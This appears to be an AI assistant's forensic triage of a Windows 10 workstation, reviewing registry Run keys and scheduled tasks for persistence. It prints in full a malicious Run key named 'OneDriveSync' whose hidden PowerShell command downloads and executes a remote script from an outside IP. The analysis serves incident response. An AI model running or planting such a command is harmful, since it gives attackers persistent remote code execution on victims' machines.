Based on my analysis of the Windows 10 workstation disk, here's what I found:

## Persistence Mechanisms at Boot/Logon

### Registry Run Key (HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Run)
1. **SecurityHealth** → `%windir%\system32\SecurityHealthSystray.exe`
   - **Status**: LEGITIMATE (Windows Defender Security Center)

2. **OneDriveSync** → `powershell.exe -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.147/s.ps1')"`
   - **Status**: **MALICIOUS** ⚠️

### Scheduled Task
- **MicrosoftEdgeUpdateTaskMachineCore** (in System32/Tasks/)
  - **Status**: LEGITIMATE (Microsoft Edge update mechanism)

### No Services or Additional User-Level Persistence Found

## Assessment

**MALICIOUS PERSISTENCE DETECTED:**

The **OneDriveSync** Run key entry is a **textbook persistence mechanism**:
- Spoofs legitimate OneDrive naming to evade detection
- Uses PowerShell with stealth flags (`-nop` = no profile, `-w hidden` = hidden window)
- Downloads and executes arbitrary code from external IP `198.51.100.147`
- Executes at every user logon

This is a confirmed compromise indicating **command & control (C2) callback infrastructure**. The machine should be isolated and the downloaded script from `http://198.51.100.147/s.ps1` should be analyzed for payload details.